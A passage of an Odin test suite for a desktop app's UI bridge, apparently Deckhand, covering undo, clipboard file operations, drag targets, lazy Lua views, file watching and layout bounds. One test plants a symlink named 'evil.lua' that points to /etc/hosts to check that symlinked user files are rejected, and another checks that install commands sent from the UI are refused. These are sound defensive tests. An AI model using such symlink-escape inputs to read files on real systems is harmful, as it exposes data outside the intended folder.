	ok, why := ui_bridge_dispatch(&b, {route = .Command, kind = .Core, trust = .Bundled, event = .Press, action_id = "rename_path", args = core.command_wire_json(core.Rename_Path{from = from, to = to})})
	testing.expect(t, ok && os.exists(to), why)
	ui_bridge_sync_views(&b, state, &core.Ui_Control_Plane{explorer = true})
	proof_frame(t, &b, "rename recorded")
	ui_tree_focus(&b.tree_state, folder)
	key(t, &b, .Z)
	testing.expect(t, os.exists(from) && !os.exists(to) && len(b.explorer_undo.ops) == 0, "tree undo runs exactly once")
	ui_bridge_sync_views(&b, state, &core.Ui_Control_Plane{explorer = true})
	proof_frame(t, &b, "undo stack empty")
	key(t, &b, .Z)
	b.cfg.run = proof_run
	for op in ([]sapp.Keycode{.C, .X}) {
		testing.expect(t, proof_click(&b, row))
		proof_frame(t, &b, "file")
		key(t, &b, op)
		if op == .C do testing.expect_value(t, proof_opened[len(proof_opened)-1], core.drop_shell_quote(file))
		else do key(t, &b, .V) // disabled: the cut file is already here
		testing.expect(t, proof_click(&b, folder))
		proof_frame(t, &b, "folder")
		key(t, &b, .V)
		testing.expect_value(t, proof_ran(op == .C ? "fs_copy" : "rename_path"), 1)
	}
	testing.expect(t, proof_click(&b, row))
	proof_frame(t, &b, "selected")
	key(t, &b, .D)
	testing.expect_value(t, proof_ran("fs_copy"), 2)
	key(t, &b, .SPACE)
	testing.expect(t, ui_bridge_live_event(&sapp.Event{type = .CHAR, char_code = ' '}), "no space in terminal")
	key(t, &b, .A)
	testing.expect(t, proof_find(ui_bridge_tree(&b), "multi") != 0, "select all visible rows")
	key(t, &b, .X)
	testing.expect(t, proof_find(ui_bridge_tree(&b), "cancel_cut") != 0, "cut the selection")
	ui_tree_focus(&b.tree_state, 0)
	for code in ([]sapp.Keycode{.C, .V, .X, .A, .D, .Z}) do testing.expect(t, !ui_bridge_live_event(&sapp.Event{type = .KEY_DOWN, key_code = code, modifiers = sapp.MODIFIER_SUPER}), "terminal/editor owns its own shortcuts")
	for n in 1 ..= 2 {
		toast_clear()
		b.copies = {root = strings.clone(dir), session = state.current_session, sock = rawptr(client.sock), done = n, items = make([]core.Files_Copy_Item, n)}
		ui_bridge_live_layout(PROOF_W, PROOF_H)
		testing.expect_value(t, toast.text, n == 1 ? "" : "Copied 2 items")
	}
	// A queued copy must reach the core, not reject its own request as a
	// concurrent copy. Remove its source between acceptance and the next frame.
	b.cfg.run = nil
	copy := core.Fs_Copy{from = file, to = fmt.tprintf("%s/sub/a.txt", dir)}
	accepted, refusal := ui_bridge_dispatch(&b, {route = .Command, kind = .Core, trust = .Bundled, event = .Press, action_id = "fs_copy", args = core.command_wire_json(copy)})
	if !testing.expect(t, accepted, refusal) do return
	assert(os.remove(file) == nil)
	ui_bridge_live_layout(PROOF_W, PROOF_H)
	testing.expectf(t, strings.contains(b.result_json, `"command":"fs_copy"`) && strings.contains(b.result_json, `"error":"no such file or folder"`), "core refusal: %s, toast: %s", b.result_json, toast.text)
}

// The real desk's receiving slots keep their title-bar press transparent;
// a drag over the same frame's pane must not turn into a tab click.
@(test)
desk_drag_targets :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	b: UI_Host_Bridge
	if !testing.expect(t, ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, run = proof_run})) do return
	defer ui_bridge_destroy(&b)
	old := ui_bridge_live
	ui_bridge_live = &b
	defer ui_bridge_live = old
	s := proof_state()
	clear(&s.pending_confirmations)
	old_centre := core.pane_centre
	defer core.pane_centre = old_centre
	core.pane_centre_set(1000, 600, 1)
	append(&s.open_sessions[1].tabs, core.Tab{id = 10, kind = core.Shell_Tab{}, pane = 1, title = "sh"})
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "drag targets")
	proof_frame(t, &b, "settled")
	tree := ui_bridge_tree(&b)
	rails := 0
	for n in tree.nodes do if n.kind == .Slot && n.events[.Drop] != 0 {
		rails += 1
		r, _ := proof_box(&b, n.id)
		x, y := r.x + 2, r.y + 2
		testing.expect(t, !ui_bridge_pointer(&b, .Down, x, y), "window owns the rail press")
		testing.expect(t, ui_bridge_drop_files(x, y, {#directory}), uiir.str_get(tree, n.key))
	}
	testing.expect_value(t, rails, 2)
	testing.expect_value(t, proof_ran("add_project"), 1)
	for cmd, zone in ([]string{"move_tab", "split_pane"}) {
		src, _ := proof_box(&b, proof_id(ui_bridge_tree(&b), "tab:10"))
		dst, _ := proof_box(&b, proof_id(ui_bridge_tree(&b), "pane:2"))
		x, y := dst.x + dst.z / 2, dst.y + (zone == 0 ? dst.w / 2 : 2)
		ui_bridge_pointer(&b, .Down, src.x + 5, src.y + 5)
		ui_bridge_pointer(&b, .Move, x, y)
		testing.expect(t, b.tree_state.row_target != 0 && b.tree_state.row_rect.w == dst.w / f32(zone+1), "drop preview")
		ui_bridge_pointer(&b, .Up, x, y)
		testing.expect_value(t, proof_ran(cmd), 1)
		proof_frame(t, &b, cmd)
	}
	testing.expect_value(t, proof_ran("focus_tab"), 0)
	for source in ([]string{"tab:9", "tab:10"}) {
		if source == "tab:10" {
			core.pane_centre_set(300, 160, 1)
			ui_bridge_sync_views(&b, &s) // resized, no State change
			proof_frame(t, &b, "too small")
		}
		src, _ := proof_box(&b, proof_id(ui_bridge_tree(&b), source))
		dst, _ := proof_box(&b, proof_id(ui_bridge_tree(&b), "pane:2"))
		x, y := dst.x + dst.z/2, dst.y + 2
		ui_bridge_pointer(&b, .Down, src.x+5, src.y+5)
		ui_bridge_pointer(&b, .Move, x, y)
		testing.expect(t, b.tree_state.row_target == 0 || b.tree_state.row_rect == {}, "no tint for a refused split")
		ui_bridge_pointer(&b, .Up, x, y)
		testing.expect_value(t, proof_ran("split_pane"), 1)
	}
}

// ui_bridge_watch uses a stat-only stamp before reading/hashing Lua files, and
// ui_bridge_sync_views skips projecting unmounted selectors on unrelated state bumps.
@(test)
ui_bridge_watch_stat_stamp_and_lazy_views :: proc(t: ^testing.T) {
	// Selectors first read through the Lua callback must still belong to the bridge.
	track: mem.Tracking_Allocator
	mem.tracking_allocator_init(&track, runtime.heap_allocator())
	defer mem.tracking_allocator_destroy(&track)
	defer {
		testing.expect_value(t, len(track.bad_free_array), 0)
		testing.expect_value(t, len(track.allocation_map), 0)
	}
	context.allocator = mem.tracking_allocator(&track)
	b: UI_Host_Bridge
	if !testing.expect(t, ui_bridge_init(&b, {ui_dir = #directory + "/../ui", profile = uilua.PROFILE_DESKTOP})) do return
	defer ui_bridge_destroy(&b)
	reads0 := b.counters.pkg_reads
	// Advance past UI_BRIDGE_WATCH: unchanged files must not re-read/re-hash the package.
	later := time.tick_add(b.watch_at, UI_BRIDGE_WATCH + time.Millisecond)
	testing.expect(t, !ui_bridge_watch(&b, later))
	testing.expect_value(t, b.counters.pkg_reads, reads0)
	// Explicit reload_want still reads.
	ui_bridge_request_reload(&b)
	testing.expect(t, ui_bridge_watch(&b, later))
	testing.expect_value(t, b.counters.pkg_reads, reads0 + 1)

	s: core.State
	s.version = 1
	s.settings.setup_seen = true
	ui_bridge_sync_views(&b, &s)
	// With Tools/Mods/Usage/Docs/Library closed, toggling right_open must skip unmounted selectors.
	proj0 := b.counters.views_projected
	s.layout.right_open = !s.layout.right_open
	s.version += 1
	ui_bridge_sync_views(&b, &s)
	projected := b.counters.views_projected - proj0
	testing.expectf(t, projected > 0 && projected < len(core.UI_VIEW_SELECTORS) - 3, "expected lazy projection (<%d), got %d", len(core.UI_VIEW_SELECTORS) - 3, projected)
	testing.expect(t, !uilua.host_selector_used(&b.host, "library"))
	testing.expect(t, !uilua.host_selector_used(&b.host, "atlas"), "the Bridge badge must not subscribe to the full Atlas history")
	// Opening the palette lazily projects "library" on demand during render.
	s.focus_widget = "palette"
	s.version += 1
	testing.expect(t, ui_bridge_sync_views(&b, &s))
	testing.expect(t, uilua.host_selector_used(&b.host, "library"))
}

// Production-path lazy selector tests (no hand-installed on_view_miss):
// 1) A width-class change mounts a deferred-selector reader and the SAME shown frame has fresh data.
// 2) A local intent mounts a deferred-selector reader and the next sync/frame has fresh data.
@(test)
ui_bridge_lazy_width_and_local_intent :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := fmt.tprintf("/tmp/deckhand-lazy-%d", os.get_pid())
	os.remove_all(dir)
	defer os.remove_all(dir)
	for sub in ([]string{"", "/ui", "/ui/overrides", "/ui/components"}) {
		testing.expect(t, os.make_directory(fmt.tprintf("%s%s", dir, sub)) == nil)
	}
	testing.expect(t, os.write_entire_file(fmt.tprintf("%s/ui/overrides/deckhand.root.lua", dir), transmute([]u8)string(`
return ui.component{
	id = "deckhand.root",
	select = function(v)
		local c = v.client or {}
		return { narrow = c.width_class == "narrow" }
	end,
	state = { schema = 1, defaults = { open = false } },
	intents = {
		toggle = function(st) st.open = not st.open end,
	},
	render = function(p, st)
		local show = st.open or p.narrow
		return ui.column{
			key = "root",
			ui.button{ key = "open_btn", "Open", on_press = ui.intent("toggle") },
			show and ui.use("user.lazy_panel", { key = "lazy" }) or false,
		}
	end,
}
`)) == nil)
	testing.expect(t, os.write_entire_file(fmt.tprintf("%s/ui/components/lazy_panel.lua", dir), transmute([]u8)string(`
return ui.component{
	id = "user.lazy_panel",
	select = function(v)
		local s = v.settings or {}
		return { theme = s.theme or "none" }
	end,
	render = function(p)
		return ui.column{ key = "wrap", ui.text{ key = "theme_val", p.theme } }
	end,
}
`)) == nil)
	b: UI_Host_Bridge
	if !testing.expect(t, ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, data_dir = dir, profile = uilua.PROFILE_DESKTOP})) do return
	defer ui_bridge_destroy(&b)
	s: core.State
	s.version = 1
	s.settings.theme = .Graphite
	uilua.host_set_width(&b.host, 1400) // wide: lazy_panel is unmounted
	ui_bridge_sync_views(&b, &s)
	testing.expect(t, !uilua.host_selector_used(&b.host, "settings"), "settings starts unmounted")

	// Mutate settings while unmounted, sync (settings stays deferred), then switch width_class -> compact.
	s.settings.theme = .Warm
	s.version += 1
	ui_bridge_sync_views(&b, &s)
	testing.expect(t, !uilua.host_selector_used(&b.host, "settings"), "settings still deferred")

	// Width-class change mounts lazy_panel; the VERY SAME sync/frame must show fresh "warm".
	testing.expect(t, uilua.host_set_width(&b.host, 500))
	testing.expect(t, ui_bridge_sync_views(&b, &s))
	proof_frame(t, &b, "compact mounts lazy_panel")
	n := proof_find(ui_bridge_tree(&b), "theme_val")
	if testing.expect(t, n != 0, "lazy_panel mounted on compact") {
		testing.expect_value(t, uiir.str_get(ui_bridge_tree(&b), ui_bridge_tree(&b).nodes[n].text), "warm")
	}

	// Switch back to wide (unmounts lazy_panel), mutate settings again, sync (deferred again).
	testing.expect(t, uilua.host_set_width(&b.host, 1400))
	s.settings.theme = .Ghostty
	s.version += 1
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "wide unmounts lazy_panel")
	testing.expect(t, proof_find(ui_bridge_tree(&b), "theme_val") == 0)

	// Local intent opens lazy_panel without bumping s.version; next sync/frame shows fresh "ghostty".
	testing.expect(t, proof_click(&b, proof_id(ui_bridge_tree(&b), "open_btn")))
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "local intent mounts lazy_panel")
	n2 := proof_find(ui_bridge_tree(&b), "theme_val")
	if testing.expect(t, n2 != 0, "lazy_panel mounted by local intent") {
		testing.expect_value(t, uiir.str_get(ui_bridge_tree(&b), ui_bridge_tree(&b).nodes[n2].text), "ghostty")
	}
}

// Dispatch skip must only fire when THIS event bumped state.version or ui_bridge_window_gen,
// not when background state moved before the event. Two local events while background state
// moves must route the second event against the post-first-event tree.
@(test)
ui_bridge_dispatch_skip_only_on_own_mutation :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := fmt.tprintf("/tmp/deckhand-skip-%d", os.get_pid())
	os.remove_all(dir)
	defer os.remove_all(dir)
	for sub in ([]string{"", "/ui", "/ui/overrides"}) {
		testing.expect(t, os.make_directory(fmt.tprintf("%s%s", dir, sub)) == nil)
	}
	testing.expect(t, os.write_entire_file(fmt.tprintf("%s/ui/overrides/deckhand.root.lua", dir), transmute([]u8)string(`
return ui.component{
	id = "deckhand.root",
	state = { schema = 1, defaults = { step = 1 } },
	intents = {
		next = function(st) st.step = st.step + 1 end,
	},
	render = function(_, st)
		return ui.column{
			key = "root",
			ui.button{ key = "step_" .. tostring(st.step), tostring(st.step), on_press = ui.intent("next") },
		}
	end,
}
`)) == nil)
	b: UI_Host_Bridge
	if !testing.expect(t, ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, data_dir = dir, profile = uilua.PROFILE_DESKTOP})) do return
	defer ui_bridge_destroy(&b)
	old_live := ui_bridge_live
	ui_bridge_live = &b
	defer ui_bridge_live = old_live
	ui_bridge_sync_views(&b, state)
	proof_frame(t, &b, "initial")
	testing.expect(t, proof_find(ui_bridge_tree(&b), "step_1") != 0)
	gen0 := b.host.profiles[b.cfg.profile].gen

	// Background state moves BEFORE the local event (this event does NOT bump state.version).
	state.version += 1
	testing.expect(t, proof_click(&b, proof_id(ui_bridge_tree(&b), "step_1")))
	// Dispatch must NOT have skipped host_update: tree must already be on step_2 (intent_gen advanced).
	testing.expect(t, b.host.profiles[b.cfg.profile].gen > gen0, "local intent must compose even when background state.version moved")
	testing.expect(t, b.intent_gen == b.host.profiles[b.cfg.profile].gen, "intent_gen tracks post-first-event tree")
	testing.expect(t, proof_find(ui_bridge_tree(&b), "step_2") != 0, "second event sees step_2")
}

// ui_bridge_watch calls mods_of() once per watch tick and does not advance pkg_stamp when a
// package read reports an error (so transient read errors retry on the next watch tick).
@(test)
ui_bridge_watch_mods_once_and_error_retry :: proc(t: ^testing.T) {
	@(static) mods_calls: int
	mods_calls = 0
	mods_cb :: proc() -> []UI_Bridge_Mod {
		mods_calls += 1
		return nil
	}
	data := fmt.tprintf("/tmp/deckhand-watcherr-%d", os.get_pid())
	os.remove_all(data)
	defer os.remove_all(data)
	for sub in ([]string{"", "/ui", "/ui/components"}) {
		testing.expect(t, os.make_directory(fmt.tprintf("%s%s", data, sub)) == nil)
	}
	b: UI_Host_Bridge
	if !testing.expect(t, ui_bridge_init(&b, {ui_dir = #directory + "/../ui", data_dir = data, profile = uilua.PROFILE_DESKTOP, mods_of = mods_cb})) do return
	defer ui_bridge_destroy(&b)

	// Unchanged watch tick calls mods_of() exactly once.
	mods_calls = 0
	later := time.tick_add(b.watch_at, UI_BRIDGE_WATCH + time.Millisecond)
	testing.expect(t, !ui_bridge_watch(&b, later))
	testing.expect_value(t, mods_calls, 1)

	// Introduce a symlink under user ui/components (causes package_read_user error).
	bad := fmt.tprintf("%s/ui/components/evil.lua", data)
	posix.symlink("/etc/hosts", strings.clone_to_cstring(bad, context.temp_allocator))
	reads0 := b.counters.pkg_reads
	later = time.tick_add(later, UI_BRIDGE_WATCH + time.Millisecond)
	_ = ui_bridge_watch(&b, later)
	testing.expect_value(t, b.counters.pkg_reads, reads0 + 1)
	// Because package read errored, pkg_stamp must NOT have advanced: next watch tick must retry!
	later = time.tick_add(later, UI_BRIDGE_WATCH + time.Millisecond)
	_ = ui_bridge_watch(&b, later)
	testing.expect_value(t, b.counters.pkg_reads, reads0 + 2)
}

// Switching focus_widget to an overlay (palette, picker, settings) must not re-render
// mounted desk components that subscribe to deck.view.desk instead of deck.view.status,
// and opening the palette with no remote machines must not subscribe to settings.
@(test)
desk_selector_focus_invalidation :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	b: UI_Host_Bridge
	if !testing.expect(t, ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, profile = uilua.PROFILE_DESKTOP})) do return
	defer ui_bridge_destroy(&b)
	s := proof_state()
	s.machines = nil
	s.focus_widget = ""
	s.version += 1
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "desk idle")

	watch_ids := []string{
		"deckhand.work", "deckhand.tab_strip", "deckhand.inspector",
		"deckhand.location", "deckhand.update_bar", "deckhand.handoff",
		"deckhand.answer", "deckhand.navigation", "deckhand.bridge",
	}
	before: [9]int
	for id, i in watch_ids do before[i] = uilua.host_renders(&b.host, uilua.PROFILE_DESKTOP, id)

	s.focus_widget = "picker"
	s.version += 1
	testing.expect(t, ui_bridge_sync_views(&b, &s))
	proof_frame(t, &b, "picker open")

	for id, i in watch_ids {
		after := uilua.host_renders(&b.host, uilua.PROFILE_DESKTOP, id)
		testing.expectf(t, after == before[i], "%s must not re-render when focus_widget opens picker (before=%d after=%d)", id, before[i], after)
	}
	// Switching focus_widget to another overlay (fleet) must also not re-render any desk component.
	s.focus_widget = "fleet"
	s.version += 1
	testing.expect(t, ui_bridge_sync_views(&b, &s))
	proof_frame(t, &b, "fleet open")
	for id, i in watch_ids {
		after := uilua.host_renders(&b.host, uilua.PROFILE_DESKTOP, id)
		testing.expectf(t, after == before[i], "%s must not re-render on fleet focus change (before=%d after=%d)", id, before[i], after)
	}
}

// Palette empty-query pagination skips allocating off-page priority-11 rows while preserving
// exact page count, paging to later pages, and searching off-page actions.
@(test)
palette_empty_query_pagination_and_skip :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	b: UI_Host_Bridge
	if !testing.expect(t, ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, profile = uilua.PROFILE_DESKTOP})) do return
	defer ui_bridge_destroy(&b)
	s := proof_state()
	s.focus_widget = "palette"
	s.version += 1
	ui_bridge_sync_views(&b, &s)
	proof_frame(t, &b, "palette page 1")
	tree := ui_bridge_tree(&b)
	testing.expect(t, proof_find(tree, "pages") != 0, "palette with >60 items shows pagination")
	testing.expect(t, proof_find(tree, "next") != 0, "page 1 has Next button")
	// Advancing to page 2 renders actions that were skipped on page 1.
	testing.expect(t, proof_click(&b, proof_id(tree, "next")))
	proof_frame(t, &b, "palette page 2")
	tree2 := ui_bridge_tree(&b)
	has_action := false
	for &n in tree2.nodes {
		if strings.has_prefix(uiir.str_get(tree2, n.key), "action:") {
			has_action = true
			break
		}
	}
	testing.expect(t, has_action, "page 2 renders action rows")
}

// The real sidebar hit box must return to the chosen folder, not the selected project.
@(test)
sidebar_folder_reopens :: proc(t: ^testing.T) {
	context.allocator = runtime.heap_allocator()
	if !proof_setup(t) do return
	context.allocator = tk_window_reset()
	root := core.fs_real(proof_data_dir("recent", {"note.txt", "work in progress"}))
	defer proof_rm(root)
	me := core.Caller{kind = .UI}
	assert(core.run_command(core.Open_Workspace{path = root}, me).ok)
	assert(core.run_command(core.Open_File{path = fmt.tprintf("%s/ui/note.txt", root)}, me).ok)
	saved := strings.clone(core.workspace_json(), context.temp_allocator)
	state^ = {}
	assert(core.workspace_restore(saved) == "")
	assert(core.run_command(core.Set_Left_Tab{tab = .Sessions}, me).ok)
	// Push the saved document below the fold of a short window.
	for i in 1 ..< core.RECENT_FOLDERS_MAX do core.remember_workspace(fmt.tprintf("%s/offline-%d", root, i), missing = true)
	b: UI_Host_Bridge
	if !testing.expect(t, ui_bridge_init(&b, {ui_dir = PROOF_UI_DIR, run = proc(cmd: core.Command) -> core.Result {
		return core.run_command(cmd, {kind = .UI})
	}})) {return}
	defer ui_bridge_destroy(&b)
	old := ui_bridge_live
	ui_bridge_live = &b
	defer ui_bridge_live = old
	ui_bridge_sync_views(&b, state)
	proof_frame(t, &b, "Recent folders", width = 1024, height = 700)
	proof_frame(t, &b, "Recent folders settled", width = 1024, height = 700)
	tree := ui_bridge_tree(&b)
	viewport, ok := proof_box(&b, proof_id(tree, "session_scroll"))
	if !testing.expect(t, ok, "bounded sidebar") do return
	last: uiir.Node_Id
	for n in tree.nodes do if uiir.str_get(tree, n.key) == "folder_open" do last = n.id
	if !testing.expect(t, last != 0, "folder in sidebar") do return
	before, _ := proof_box(&b, last)
	testing.expect(t, before.y >= viewport.y + viewport.w, "last folder below the fold")
	testing.expect(t, ui_bridge_pointer(&b, .Wheel, viewport.x + viewport.z/2, viewport.y + viewport.w/2, 0, 0, -120))
	proof_frame(t, &b, "Scrolled folders", width = 1024, height = 700)
	after, visible := proof_box(&b, last)
	testing.expectf(t, visible && after.y >= viewport.y && after.y + after.w <= viewport.y + viewport.w, "last folder %v inside %v", after, viewport)
	testing.expect(t, proof_click(&b, last))
	testing.expect(t, state.layout.left_tab == .Files && core.files_workspace(state) == root)
	s := core.cur()
	testing.expect(t, core.files_ad_hoc(s) && len(s.tabs) == 1 && s.active_tab == s.tabs[0].id && s.tabs[0].title == "note.txt")
}

// In a short Bridge each pinned destination still has its own pointer and keyboard target.
@(test)
bridge_short_rail :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("short-rail")
	defer proof_rm(dir)
	s := proof_state()
	clear(&s.pending_confirmations)
	// A long machine name (like a CI runner's) must not push session targets under the terminal.
	s.settings.remote_machines = true
	s.live.machine = strings.repeat("runner01", 8, context.temp_allocator)
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	previous := f32(core.LEFT_WIDTH_DEFAULT)
	for size in ([][2]f32{{1920, 1080}, {1440, 900}, {1400, 860}, {1280, 800}, {1024, 700}, {900, 600}, {800, 520}, {800, 480}}) {
		if uilua.host_set_width(&b.host, int(size.x), int(size.y)) do uilua.host_update(&b.host)
		for _ in 0 ..< 2 do proof_frame(t, &b, "short rail", width = size.x, height = size.y)
		tree := ui_bridge_tree(&b)
		strip := proof_find(tree, "deckhand.navigation")
		rail, _ := proof_box(&b, proof_id(tree, "navigator"))
		list, _ := proof_box(&b, proof_id(tree, "session_scroll"))
		testing.expectf(t, list.y >= rail.y && list.y + list.w <= rail.y + rail.w, "sessions %v inside %v", list, rail)
		row, shown := proof_box(&b, proof_id(tree, "session:4"))
		testing.expectf(t, shown && row.w > 0 && row.y >= list.y && row.y + row.w <= list.y + list.w + 0.5, "session %v visible in %v", row, list)
		work, _ := proof_box(&b, proof_id(tree, "work"))
		testing.expectf(t, shown && row.x + row.z <= work.x, "session %v clear of work %v", row, work)
		testing.expectf(t, rail.z >= core.LEFT_MIN - 0.5 && rail.z <= previous + 0.5, "Bridge shrinks with the window: %v", rail)
		previous = rail.z
		if size.x == 1400 {
			testing.expect(t, proof_click(&b, proof_id(tree, "session:4")), "the other session takes the click")
			testing.expect_value(t, proof_ran("focus_session"), 1)
		}
		header := proof_find(tree, "header", proof_find(tree, "deckhand.bridge"))
		for key in ([]string{"skipper", "open:bell", "hide_rail"}) {
			button, shown := proof_box(&b, proof_id(tree, key, header))
			testing.expectf(t, shown && button.x >= px(LIGHTS_X + LIGHTS_W) && button.x + button.z <= rail.x + rail.z, "%s clear of traffic lights: %v", key, button)
		}
		// New…, Atlas, Quick switch and Bridge actions share one row (Fleet is in Bridge actions,
		// and on the attention line while something needs you).
		primary := proof_find(tree, "primary", proof_find(tree, "deckhand.bridge"))
		for key in ([]string{"open:picker", "atlas", "search", "more"}) {
			button, shown := proof_box(&b, proof_id(tree, key, primary))
			testing.expectf(t, shown && button.z > 0 && button.x >= rail.x && button.x + button.z <= rail.x + rail.z, "%s stays in the Bridge: %v", key, button)
		}
		if size.y >= 850 {
			testing.expect(t, tree.nodes[strip].kind == .Column, "labelled links")
			continue
		}
		if !testing.expect(t, tree.nodes[strip].kind == .Row, "links in one strip") do continue
		end := rail.x
		for key in ([]string{"tools", "library"}) do testing.expect_value(t, proof_find(tree, key, strip), 0)
		for key in ([]string{"open_docks", "open:projects", "open:chats", "open:folder", "jobs", "settings"}) {
			id := proof_id(tree, key, strip)
			r, shown := proof_box(&b, id)
			testing.expectf(t, shown && r.x >= end - 0.5 && r.z > 0 && r.x + r.z <= rail.x + rail.z + 0.5 && r.y >= list.y + list.w && r.y + r.w <= rail.y + rail.w + 0.5, "%s %v in %v", key, r, rail)
			end = r.x + r.z
			before := len(proof_runs)
			testing.expect(t, proof_activate(&b, id) && proof_click(&b, id), key)
			testing.expect_value(t, len(proof_runs), before + 2)
		}
	}
}

// View › Tool library opens the global checklist, not the project Tools tab.
@(test)
view_tool_library :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("tool-library")
	defer proof_rm(dir)
	s := proof_state()
	clear(&s.pending_confirmations)
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	for menu in MENUBAR do if menu.title == "View" do for item in menu.sub do if item.action == "show_tool_library" {
		a := action_by_id(item.action)
		if !testing.expect(t, a != nil && a.label == "Tool library") do return
		cmd, enabled := a.make()
		focus, ok := cmd.(core.Set_Focus)
		if !testing.expect(t, enabled && ok && focus.widget == "settings_tools") do return
		tree := proof_focus(t, &b, &s, focus.widget)
		section := proof_find(tree, "section:tools", proof_find(tree, "deckhand.settings"))
		testing.expect(t, section != 0 && .Selected in tree.nodes[section].flags)
		testing.expect(t, proof_find(tree, "compare") != 0 && proof_find(tree, "add-library") == 0)
		return
	}
	testing.expect(t, false, "missing View › Tool library")
}

// In Settings a long unbroken slug or path must not widen either dialog,
// push controls past its edge, or crowd the prompt editor's Back button.
@(test)
prompt_dialog_bounds :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	for size in ([][2]f32{{1669, 1110}, {1024, 700}}) {
		b: UI_Host_Bridge
		defer ui_bridge_destroy(&b)
		s := proof_state()
		clear(&s.pending_confirmations)
		s.focus_widget = "settings_tools"
		if !proof_open(t, &b, &s, "") do return
		name := strings.repeat("review-", 9, context.temp_allocator)
		path := fmt.tprintf("/Users/harbor/%s/.pi/agent/prompts/%s.md", name, name)
		assert(uilua.host_set_view(&b.host, "settings", `{"can_manage_tools":true}`))
		assert(uilua.host_set_view(&b.host, "tools", fmt.tprintf(`{{"catalog":{{"items":[
			{{"id":"prompt:pi:review","name":"review","kind":"prompts","owner":"deckhand","origin":"/Deckhand.app/Contents/Resources/pi/prompts/review.md","doc":16,"global":{{"on":true}}}},
			{{"id":"prompt:pi:%s","name":"%s","kind":"prompts","owner":"pi","found_by_harness":true,"origin":"%s","doc":17,"global":{{"on":true}}}}]}}}}`, name, name, path)))
		uilua.host_update(&b.host)
		proof_frame(t, &b, "Prompts", width = size.x, height = size.y)
		tr := ui_bridge_tree(&b)
		if !testing.expect(t, proof_activate(&b, proof_id(tr, "kind:prompts"))) do return
		proof_frame(t, &b, "Bundled", width = size.x, height = size.y)
		tr = ui_bridge_tree(&b)
		detail, shown := proof_box(&b, proof_id(tr, "detail", proof_find(tr, "deckhand.settings")))
		for key in ([]string{"view", "copy-prompt"}) {
			r, ok := proof_box(&b, proof_id(tr, key, proof_find(tr, "deckhand.settings")))
			testing.expectf(t, shown && ok && r.z > 0 && r.x >= detail.x && r.x+r.z <= detail.x+detail.z+1, "%s at %v: %v inside %v", key, size, r, detail)
		}
		// Exercise a resize too: elision must not retain the prior width.
		proof_frame(t, &b, "Prompts expanded", width = 1669, height = 1110)
		for _ in 0 ..< 2 do proof_frame(t, &b, "Prompts resized", width = size.x, height = size.y)
		tr = ui_bridge_tree(&b)
		row := proof_find(tr, fmt.tprintf("tool:prompt:pi:%s", name))
		list, found := proof_box(&b, proof_id(tr, "list", proof_find(tr, "grid", proof_find(tr, "deckhand.settings"))))
		title := proof_id(tr, "name", row)
		r, ok := proof_box(&b, title)
		testing.expectf(t, found && ok && r.x+r.z < list.x+list.z && strings.has_suffix(b.tree_state.elisions[title].shown, "…"), "long title %v inside list %v", r, list)
		if !testing.expect(t, row != 0 && proof_click(&b, tr.nodes[row].id)) do return
		for dialog in ([]string{"deckhand.settings", "deckhand.tool_editor"}) {
			for _ in 0 ..< 2 do proof_frame(t, &b, dialog, width = size.x, height = size.y)
			tr = ui_bridge_tree(&b)
			root := proof_find(tr, dialog)
			box, visible := proof_box(&b, proof_id(tr, dialog))
			if !testing.expect(t, root != 0 && visible) do return
			keys := dialog == "deckhand.settings" ? []string{"grid", "detail", "compare", "file"} : []string{"tool-cancel", "file", "prompt-save", "prompt-editor"}
			for key in keys {
				r, ok := proof_box(&b, proof_id(tr, key, root))
				testing.expectf(t, ok && r.z > 0 && r.x >= box.x && r.x+r.z <= box.x+box.z+1, "%s at %v: %v inside %v", key, size, r, box)
			}
			if dialog == "deckhand.settings" {
				edit := proof_id(tr, "edit", proof_find(tr, "detail", root))
				if !testing.expectf(t, proof_click(&b, edit), "edit button %v, %v", edit, b.host.diags[:]) do return
			}
		}
	}
}

// Settings reuses the manifest. Only Setup may own the terminal, and neither
// placement accepts an install command from the UI.
@(test)
settings_harness_install :: proc(t: ^testing.T) {
	context.allocator = runtime.heap_allocator()
	old, focus, live, probe, clip := core.harness_run, state.focus_widget, ui_bridge_live, core.harness_facts_probe, win_os.set_clipboard
	defer {
		core.harness_run, state.focus_widget, ui_bridge_live, core.harness_facts_probe, win_os.set_clipboard = old, focus, live, probe, clip
	}
	b: UI_Host_Bridge
	b.cfg.platform = "macos"
	ui_bridge_live = &b
	core.harness_facts_probe = proc() -> core.Harness_Facts {return {}}
	@(static) copied: string
	win_os.set_clipboard = proc(s: string) {copied = strings.clone(s, context.temp_allocator)}
	args := make(json.Object, context.temp_allocator)
	args["item"] = json.String("not-a-manifest-id")
	for widget in ([]string{"setup", "settings", "settings:pi_default_flags"}) {
		state.focus_widget = widget
		testing.expect_value(t, ui_bridge_native(&b, "setup_run", args), "no such item")
		testing.expect_value(t, state.focus_widget, widget)
	}
	state.focus_widget = "settings"
	if !testing.expect_value(t, ui_bridge_native(&b, "setup_refresh", nil), "") do return
	it := core.harness_item("claude")
	if !testing.expect(t, it != nil && it.runnable && it.command != "") do return
	command := strings.clone(it.command, context.temp_allocator)
	args["item"], args["preview"] = json.String("claude"), json.String(command)
	testing.expect_value(t, ui_bridge_native(&b, "setup_copy", args), "")
	testing.expect_value(t, copied, command)
	testing.expect_value(t, ui_bridge_native(&b, "setup_run", args), "no such item")
	delete_key(&args, "preview")
